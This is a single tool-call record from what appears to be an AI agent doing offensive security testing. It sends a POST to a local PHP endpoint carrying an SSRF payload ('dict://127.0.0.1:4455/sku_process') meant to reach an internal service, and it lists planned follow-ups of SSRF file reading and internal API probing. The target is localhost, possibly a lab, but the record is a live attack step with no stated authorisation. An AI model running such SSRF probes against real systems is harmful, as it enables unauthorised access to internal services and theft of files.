# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test dict and ftp protocols for SSRF bypass to access internal service","directly_call_identifier":"ssrf_probe_dict_ftp_protocols","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=dict://127.0.0.1:4455/sku_process","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"next_movements":[{"id":"try_ssrf_file_read","op":"doing"},{"id":"probe_internal_api_endpoints","op":"doing"}]}
```

